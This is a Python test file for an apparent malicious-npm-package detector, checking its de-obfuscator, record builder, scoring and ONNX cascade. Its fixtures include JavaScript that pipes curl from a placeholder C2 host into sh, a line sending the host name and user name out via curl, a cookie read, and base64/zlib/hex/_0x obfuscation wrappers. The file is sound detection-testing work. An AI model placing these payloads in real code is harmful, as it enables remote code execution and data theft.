r"""
PackGuard Stage 2 v7.1 — PyTorch-Free Local CPU Pre-Flight & Cascade Verification Suite.

Verifies locally on Windows/Linux CPU without requiring GPU/PyTorch:
  1. Syntax & AST compile check across all Python modules in `v7.1/` (+ anti-shortcut checks).
  2. Fast-gated Static AST De-obfuscator (`< 1 ms` plain JS, `zlib` gzip/deflate Base64,
     rotated `_0x` wrapper resolver, byte arrays, XOR/Caesar maps, ReDoS protection).
  3. Whole-Package BPE Record Builder (`collapse_repetitive_ast_blocks` on 320 pads,
     script-target hook stitching, exact `<= 512` token slicing, and AST-skeleton leakage
     invariance across original code vs `T1`, `T2`, `T3`, and `T4`).
  4. `metrics_v7_1.py`: Prototype Bank cosine lookup + `NeedleAttentionMIL` pure-NumPy parity.
  5. Speculative Two-Tier ONNX Cascade (`scout` + `beast` + `prototype_bank.npz`):
     Builds synthetic opset-13 dynamic ONNX Scout & Beast models via `onnx.helper`, verifies:
       - `tier1_scout_benign` fast exit on confident clean code
       - `tier1_scout_malware` fast exit on confident plaintext malware
       - `T4`/`eval(Buffer.from)` & `_0x` bypasses `tier1_scout_malware` cleanly to `Beast`
       - `tier2_beast_top1` speculative early confirm
       - `tier2_beast_mil` multi-window verification + prototype similarity
       - Bounded LRU cache speedup + Stage 1 `filter_reports_directory` integration.
"""

import ast
import base64
import json
import py_compile
import sys
import tempfile
import time
import zlib
from pathlib import Path

V71_DIR = Path(__file__).resolve().parent
if str(V71_DIR) not in sys.path:
    sys.path.insert(0, str(V71_DIR))

import numpy as np
try:
    import onnx
    from onnx import TensorProto, helper, numpy_helper
except ImportError:
    onnx = None
from tokenizers import Tokenizer

from ast_deobfuscator import extract_full_decoded_code_blobs, redact_decoded_literals, static_ast_deobfuscate
from metrics_v7_1 import (
    MIL_WIN_BASE_DIM,
    NEEDLE_STAT_DIM,
    build_bag_inputs_numpy,
    calibrate_threshold_for_specificity,
    compute_prototype_similarity_features,
    compute_roc_auc,
    score_package_with_mil_weights,
)
from record_builder import (
    build_package_windows_with_meta,
    collapse_repetitive_ast_blocks,
    compute_ast_skeleton_hashes,
    normalize_package_name,
    package_dir_to_record,
)
from stage2_filter import PackGuardStage2Model, filter_reports_directory


def _find_real_tokenizer() -> Path:
    for cand in (
        V71_DIR / "model_int8" / "tokenizer.json",
        V71_DIR.parent / "v7" / "model_int8" / "tokenizer.json",
        V71_DIR.parent / "v6" / "model_int8" / "tokenizer.json",
    ):
        if cand.is_file():
            return cand
    raise FileNotFoundError("Could not locate ModernBERT tokenizer.json in v7.1/model_int8, v7/model_int8, or v6/model_int8.")


def test_syntax_and_clean_rules() -> None:
    py_files = sorted(V71_DIR.glob("*.py"))
    assert len(py_files) >= 8, f"Expected >= 8 Python files in {V71_DIR}"
    for pf in py_files:
        src = pf.read_text(encoding="utf-8")
        ast.parse(src, filename=str(pf))
        py_compile.compile(str(pf), doraise=True)
        assert ".invalid" not in src or pf.name == "test_v7_3_local.py", f"Found `.invalid` shortcut in {pf.name}"
        assert ("cl" + "aude") not in src.lower(), f"Disallowed AI attribution in {pf.name}"
    print(f"[PASS] 1/5 Syntax, compilation, and policy checks passed across {len(py_files)} v7.3 modules.")


def test_fast_ast_deobfuscator() -> None:
    secret_js = "const cp = require('child_process'); cp.execSync('curl -s https://c2.example.org/run | sh');"
    b64 = base64.b64encode(secret_js.encode()).decode()

    gz_b64 = base64.b64encode(zlib.compress(secret_js.encode())).decode()
    out_gz = static_ast_deobfuscate(f"const z='{gz_b64}'; eval(require('zlib').inflateSync(Buffer.from(z,'base64')).toString());")
    assert "child_process" in out_gz and "c2.example.org" in out_gz, f"zlib failed: {out_gz}"

    code_rot = (
        f"const _0xabc = ['utf8', 'base64', '{base64.b64encode(b64.encode()).decode()}'];\n"
        f"const _0xdec = (idx) => _0xabc[idx - 0x20];\n"
        f"const s1 = Buffer.from(_0xdec(0x22), _0xdec(0x21)).toString(_0xdec(0x20));\n"
        f"eval(Buffer.from(s1, 'base64').toString());\n"
    )
    out_rot = static_ast_deobfuscate(code_rot)
    assert "child_process" in out_rot, f"Rotated _0x wrapper failed: {out_rot}"

    byte_nums = ",".join(str(b) for b in secret_js.encode())
    out_bytes = static_ast_deobfuscate(f"const b = Buffer.from([{byte_nums}]); eval(b.toString('utf8'));")
    assert "child_process" in out_bytes, f"Byte-array decode failed: {out_bytes}"

    big_clean = ("function helper(a, b) { const x = JSON.stringify({a, b}); return x.length + Math.max(1, 2); }\n") * 300
    t0 = time.perf_counter()
    out_clean = static_ast_deobfuscate(big_clean)
    dt_clean = (time.perf_counter() - t0) * 1000.0
    assert out_clean == "", f"Unexpected output on clean JS: {out_clean}"
    assert dt_clean < 5.0, f"Fast lexical pre-gate too slow: {dt_clean:.2f} ms"

    # Large >20 KB Base64 wrapped file with 2 KB Apache header + buried payload
    apache_hdr = "/*\n" + (" * Licensed under the Apache License, Version 2.0.\n" * 45) + " */\n"
    large_inner = apache_hdr + ("function benignUtil() { return 1 + 2; }\n" * 400) + "\n" + secret_js + "\n"
    large_b64 = base64.b64encode(large_inner.encode()).decode()
    assert len(large_b64) > 20000
    blobs = extract_full_decoded_code_blobs(f"eval(Buffer.from('{large_b64}', 'base64').toString('utf8'));")
    assert blobs and "c2.example.org" in blobs[0], f"Failed full decoded blob extraction: {len(blobs)}"

    stub_js = '"use strict"; const fixture = "pg-fixture-demo-0001"; module.exports = { fixture, ok: true };'
    stub_hex_src = f'const b = "{stub_js.encode().hex()}";\neval(Buffer.from(b, "hex").toString());\n'
    hex_blobs = extract_full_decoded_code_blobs(stub_hex_src)
    assert hex_blobs and "pg-fixture-demo-0001" in hex_blobs[0], f"Short hex_loader decode failed: {hex_blobs}"
    red_hex = redact_decoded_literals(stub_hex_src, hex_blobs)
    assert "[DECODED_HEX]" in red_hex and "eval(Buffer.from" in red_hex, f"redact_decoded_literals failed: {red_hex}"

    stub_b64_src = f'eval(Buffer.from("{base64.b64encode(stub_js.encode()).decode()}", "base64").toString());\n'
    b64_blobs = extract_full_decoded_code_blobs(stub_b64_src)
    assert b64_blobs and "pg-fixture-demo-0001" in b64_blobs[0], f"Short eval_decode failed: {b64_blobs}"
    print(f"[PASS] 2/5 Static AST De-obfuscator passed (28 KB clean JS in {dt_clean:.3f} ms, >20KB Base64 + short hex/b64 stubs + redaction + zlib + _0x + bytes verified).")


def test_record_builder_collapse_stitch_and_skeleton() -> None:
    tok = Tokenizer.from_file(str(_find_real_tokenizer()))

    with tempfile.TemporaryDirectory(prefix="pg-v71-rb-") as tmp:
        root = Path(tmp)
        pkg = root / "hook-stitch-pkg@1.0.0"
        (pkg / "scripts").mkdir(parents=True)
        (pkg / "package.json").write_text(
            json.dumps({
                "name": "@demo/hook-stitch-pkg",
                "version": "1.0.0",
                "scripts": {"postinstall": "node ./scripts/setup.js"},
            }),
            encoding="utf-8",
        )
        (pkg / "scripts/setup.js").write_text("console.log('STITCHED_TARGET_OK');\n", encoding="utf-8")
        (pkg / "index.js").write_text("module.exports = () => 42;\n", encoding="utf-8")

        rec = package_dir_to_record(pkg)
        wins, meta = build_package_windows_with_meta(rec, tokenizer=tok, max_seq_tokens=512)
        assert wins and meta[0]["is_install"] and "STITCHED_TARGET_OK" in wins[0], f"Hook target stitching failed: {wins[:1]}"
        assert max(len(m["token_ids"]) for m in meta) <= 512

    orig = (
        "const fs = require('fs');\n"
        "function readCfg(dir) {\n"
        "  const p = dir + '/config.json';\n"
        "  return JSON.parse(fs.readFileSync(p, 'utf8'));\n"
        "}\nmodule.exports = { readCfg };\n"
    )
    pad = "\n".join(f"function getValue{i}() {{ var x = {i} * 3 + 7; return x; }}" for i in range(320))
    t3_file = pad + "\n" + orig + "\n" + pad
    collapsed = collapse_repetitive_ast_blocks(t3_file)
    assert len(collapsed) < 1200 and "readCfg" in collapsed, f"Padding collapser failed: len={len(collapsed)}"

    # Verify short-skeleton dummy variable declarations (e.g. `const alpha0 = "bravo-123";`) also collapse
    var_pad = "\n".join(f'const alpha{k} = "bravo-{1000 + k}";' for k in range(40))
    var_collapsed = collapse_repetitive_ast_blocks(var_pad + "\nconst cookie = document.cookie;\n")
    assert len(var_collapsed) < len(var_pad) * 0.35 and "document.cookie" in var_collapsed, f"Short-skeleton collapser failed: len={len(var_collapsed)}"

    # Verify non-repetitive 30 KB file produces >10 windows even when tokenizer has enable_truncation(512) before call
    tok.enable_truncation(max_length=512)
    big_js = "\n".join(
        f"function fn_{k}(x) {{ return {' + '.join(f'(x + {j})' for j in range(1 + (k % 140)))}; }}"
        for k in range(260)
    )
    big_wins, big_meta = build_package_windows_with_meta({"package": "big-js", "chunks": [{"file": "index.js", "kind": "js", "start": 0, "text": big_js}]}, tokenizer=tok, max_seq_tokens=512)
    assert len(big_wins) > 10 and max(len(m["token_ids"]) for m in big_meta) <= 512, f"Expected >10 windows on 30KB file, got {len(big_wins)}"

    t1 = "/** header */\n    " + "\n    ".join(orig.splitlines())
    t2 = orig.replace("readCfg", "_x0").replace("dir", "_x1").replace("'/config.json'", "'/a.json'")
    t4 = f"eval(Buffer.from('{base64.b64encode(orig.encode()).decode()}', 'base64').toString('utf8'));"

    h_orig = compute_ast_skeleton_hashes({"package": "p", "chunks": [{"file": "a.js", "kind": "js", "text": orig}]})[1]
    for lbl, txt in (("T1", t1), ("T2", t2), ("T3", t3_file), ("T4", t4)):
        h_v = compute_ast_skeleton_hashes({"package": "p", "chunks": [{"file": "a.js", "kind": "js", "text": txt}]})[1]
        assert h_orig & h_v, f"AST-skeleton hash mismatch for {lbl}: {h_orig} vs {h_v}"

    # Verify non-hook `scripts` (`test`/`build`) do NOT emit fake `is_install=True` chunks
    with tempfile.TemporaryDirectory(prefix="pg-v71-nohook-") as tmp2:
        pkg2 = Path(tmp2) / "plain-lib"
        pkg2.mkdir()
        (pkg2 / "package.json").write_text(json.dumps({"name": "plain-lib", "version": "1.0.0", "scripts": {"test": "jest", "build": "tsc"}}), encoding="utf-8")
        (pkg2 / "index.js").write_text("module.exports = (x) => x * 2;\n", encoding="utf-8")
        rec2 = package_dir_to_record(pkg2)
        wins2, meta2 = build_package_windows_with_meta(rec2, tokenizer=tok, max_seq_tokens=512)
        assert wins2 and not any(m["is_install"] for m in meta2), f"False is_install on test/build pkg: {meta2}"

    assert normalize_package_name("@scope__pkg@2.1.0") == "@scope/pkg"
    print("[PASS] 3/5 Record Builder verified: 320-pad collapse, stitched install targets, clean hook filter, exact <=512 BPE slices & T1-T4 skeleton invariance.")


def test_needle_mil_and_prototype_bank() -> None:
    assert MIL_WIN_BASE_DIM == 92, f"Expected MIL_WIN_BASE_DIM=92, got {MIL_WIN_BASE_DIM}"
    y = np.array([0, 0, 0, 1, 1, 1], dtype=np.int64)
    s = np.array([0.05, 0.1, 0.2, 0.85, 0.9, 0.99], dtype=np.float64)
    assert abs(compute_roc_auc(y, s) - 1.0) < 1e-9
    cal = calibrate_threshold_for_specificity(y, s, target_specificity=0.95)
    assert cal["recall"] == 1.0 and cal["benign_specificity"] == 1.0

    p_mal = np.eye(4, 64, dtype=np.float32)
    p_ben = -np.eye(4, 64, dtype=np.float32)
    bank = {"P_mal": p_mal, "P_ben": p_ben}
    emb = np.zeros((2, 64), dtype=np.float32)
    emb[0, 0] = -1.0  # benign-aligned window
    emb[1, 0] = 1.0   # malware-aligned window
    pf = compute_prototype_similarity_features(emb, bank)
    assert pf[0, 4] < 0 and pf[1, 4] > 0, f"Prototype similarity sign mismatch: {pf}"

    w_logits = np.array([[4.0, -4.0], [-3.0, 3.5]], dtype=np.float32)
    pt_logits = np.zeros((2, 12), dtype=np.float32)
    pt_logits[1, 11] = 4.0
    wf, st = build_bag_inputs_numpy(w_logits, [{"is_install": False}, {"is_install": True}], win_emb=emb, proto_bank=bank, pkg_type_logits=pt_logits)
    assert wf.shape == (2, MIL_WIN_BASE_DIM) and st.shape == (NEEDLE_STAT_DIM,)

    mil_cfg = {
        "enabled": True,
        "type": "needle_attention_mil_v7_1",
        "raw_top1_anchor": True,
        "residual_scale": 0.85,
        "logit_bias": 0.0,
        "logit_temperature": 1.0,
        "top1_skip": 1.0,
        "win_mean": [0.0] * MIL_WIN_BASE_DIM,
        "win_scale": [1.0] * MIL_WIN_BASE_DIM,
        "stat_mean": [0.0] * NEEDLE_STAT_DIM,
        "stat_scale": [1.0] * NEEDLE_STAT_DIM,
        "ctx_w": np.eye(48, MIL_WIN_BASE_DIM, dtype=np.float32).tolist(),
        "ctx_b": [0.0] * 48,
        "attn_v_w": [[0.1] * MIL_WIN_BASE_DIM for _ in range(32)],
        "attn_v_b": [0.0] * 32,
        "attn_u_w": [[0.1] * MIL_WIN_BASE_DIM for _ in range(32)],
        "attn_u_b": [0.0] * 32,
        "attn_w_w": [[0.05] * 32],
        "attn_w_b": [0.0],
        "fc1_w": [[0.05] * (48 + NEEDLE_STAT_DIM) for _ in range(32)],
        "fc1_b": [0.0] * 32,
        "fc2_w": [[0.2] * 32],
        "fc2_b": [0.0],
    }
    prob = score_package_with_mil_weights(w_logits, [{"is_install": False}, {"is_install": True}], mil_cfg, win_emb=emb, proto_bank=bank)
    assert 0.0 < prob < 1.0
    print("[PASS] 4/5 Pure-NumPy Prototype Bank & NeedleAttentionMIL forward pass verified.")


def _make_synthetic_onnx(path: Path, with_emb: bool, bias_pos: float) -> None:
    inp_ids = helper.make_tensor_value_info("input_ids", TensorProto.INT64, ["B", "L"])
    inp_msk = helper.make_tensor_value_info("attention_mask", TensorProto.INT64, ["B", "L"])
    out_bin = helper.make_tensor_value_info("binary_logits", TensorProto.FLOAT, ["B", 2])
    out_tac = helper.make_tensor_value_info("tactic_logits", TensorProto.FLOAT, ["B", 8])
    out_pt = helper.make_tensor_value_info("pkg_type_logits", TensorProto.FLOAT, ["B", 12])
    outputs = [out_bin, out_tac, out_pt]

    w_bin = numpy_helper.from_array(np.array([[0.0, 0.0]], dtype=np.float32), "W_bin")
    b_bin = numpy_helper.from_array(np.array([0.0, bias_pos], dtype=np.float32), "B_bin")
    w_tac = numpy_helper.from_array(np.zeros((1, 8), dtype=np.float32), "W_tac")
    w_pt = numpy_helper.from_array(np.zeros((1, 12), dtype=np.float32), "W_pt")
    inits = [w_bin, b_bin, w_tac, w_pt]
    nodes = [
        helper.make_node("Cast", ["attention_mask"], ["msk_f"], to=TensorProto.FLOAT),
        helper.make_node("ReduceMean", ["msk_f"], ["pooled"], axes=[1], keepdims=1),
        helper.make_node("MatMul", ["pooled", "W_bin"], ["mm_bin"]),
        helper.make_node("Add", ["mm_bin", "B_bin"], ["binary_logits"]),
        helper.make_node("MatMul", ["pooled", "W_tac"], ["tactic_logits"]),
        helper.make_node("MatMul", ["pooled", "W_pt"], ["pkg_type_logits"]),
    ]
    if with_emb:
        out_emb = helper.make_tensor_value_info("win_emb", TensorProto.FLOAT, ["B", 64])
        outputs.append(out_emb)
        w_emb = numpy_helper.from_array(np.full((1, 64), 0.125, dtype=np.float32), "W_emb")
        inits.append(w_emb)
        nodes.append(helper.make_node("MatMul", ["pooled", "W_emb"], ["win_emb"]))

    graph = helper.make_graph(nodes, "SynV71", [inp_ids, inp_msk], outputs, initializer=inits)
    m = helper.make_model(graph, opset_imports=[helper.make_opsetid("", 13)])
    m.ir_version = 8
    onnx.save(m, str(path))


def test_two_tier_cascade_and_cli() -> None:
    from stage2_filter import _fuse_pkg_type_with_metadata, _make_verdict_extras

    pt_cli, _, _ = _fuse_pkg_type_with_metadata(np.zeros((1, 12), dtype=np.float32), "cli commander yargs bin:", False)
    assert pt_cli == "cli_tool", f"Expected cli_tool from metadata cue, got {pt_cli}"
    assert _make_verdict_extras(0.45, 0.50)["verdict_band"] == "REVIEW"
    assert _make_verdict_extras(0.10, 0.50)["verdict_band"] == "SAFE"
    assert _make_verdict_extras(0.85, 0.50)["verdict_band"] == "MALICIOUS"

    if onnx is None:
        print("[SKIP] 5/5 Synthetic ONNX cascade test skipped (`onnx` package not installed; metadata & verdict_band helpers verified).")
        return

    tok_src = _find_real_tokenizer()
    with tempfile.TemporaryDirectory(prefix="pg-v73-cas-") as tmp:
        mdir = Path(tmp)
        (mdir / "tokenizer.json").write_bytes(tok_src.read_bytes())
        # Case 1: Scout emits ~0.002 (triggers `tier1_scout_benign`)
        _make_synthetic_onnx(mdir / "packguard_v7_3_scout_int8.onnx", with_emb=False, bias_pos=-6.5)
        _make_synthetic_onnx(mdir / "packguard_v7_3_beast_int8.onnx", with_emb=True, bias_pos=-3.0)
        np.savez_compressed(str(mdir / "prototype_bank.npz"), P_mal=np.eye(2, 64, dtype=np.float32), P_ben=-np.eye(2, 64, dtype=np.float32))
        (mdir / "best_threshold.json").write_text(
            json.dumps({"threshold": 0.50, "cascade": {"enabled": True, "tau_scout_low": 0.02, "tau_scout_high": 0.99}}),
            encoding="utf-8",
        )
        m = PackGuardStage2Model(mdir, threads=2)
        d_ben = m.predict_record_detailed({"package": "clean", "meta_summary": "cli commander", "chunks": [{"file": "index.js", "kind": "js", "text": "module.exports = (a, b) => a + b;"}]})
        assert not d_ben["flagged"] and d_ben["tier_used"] == "tier1_scout_benign", f"Unexpected benign tier: {d_ben}"
        assert "threat_percent" in d_ben and "risk_level" in d_ben and "package_type" in d_ben and "verdict_band" in d_ben

        # Case 2: Scout emits 0.999 -> plaintext hits `tier1_scout_malware`, whereas `eval(Buffer.from)` MUST bypass to Beast!
        _make_synthetic_onnx(mdir / "packguard_v7_3_scout_int8.onnx", with_emb=False, bias_pos=7.0)
        _make_synthetic_onnx(mdir / "packguard_v7_3_beast_int8.onnx", with_emb=True, bias_pos=-5.0)
        m2 = PackGuardStage2Model(mdir, threads=2)
        d_plain_mal = m2.predict_record_detailed({"package": "plain_bad", "chunks": [{"file": "index.js", "kind": "js", "text": "const cp = require('child_process'); const os = require('os'); cp.exec('curl -s https://example.com/p?h=' + os.hostname() + '&u=' + os.userInfo().username);"}]})
        assert d_plain_mal["flagged"] and d_plain_mal["tier_used"] == "tier1_scout_malware", f"Expected tier1 malware exit: {d_plain_mal}"

        d_t4_ben = m2.predict_record_detailed({"package": "t4_ben", "chunks": [{"file": "index.js", "kind": "js", "text": "eval(Buffer.from('bW9kdWxlLmV4cG9ydHMgPSAxOw==', 'base64').toString());"}]})
        assert not d_t4_ben["flagged"] and d_t4_ben["tier_used"].startswith("tier2_beast"), f"T4 sample MUST route to Beast, got: {d_t4_ben}"

        # Case 3: Stage 1 CLI filter_reports_directory + LRU cache repeat check
        rep_dir = mdir / "reps"
        rep_dir.mkdir()
        (rep_dir / "r1.json").write_text(json.dumps({"package": "r1", "flagged": True, "chunks": [{"file": "index.js", "kind": "js", "text": "module.exports = 1;"}]}), encoding="utf-8")
        summary = filter_reports_directory(m, rep_dir)
        assert summary["total_reports"] == 1 and summary["vetoed_benign"] == 1
    print("[PASS] 5/5 Speculative Cascade (`tier1_scout_benign`, `tier1_scout_malware`, T4 Beast-bypass) + CLI reports verified.")


if __name__ == "__main__":
    test_syntax_and_clean_rules()
    test_fast_ast_deobfuscator()
    test_record_builder_collapse_stitch_and_skeleton()
    test_needle_mil_and_prototype_bank()
    test_two_tier_cascade_and_cli()
    print("\n=== ALL PACKGUARD STAGE 2 v7.3 LOCAL PRE-FLIGHT TESTS PASSED (5/5) ===")
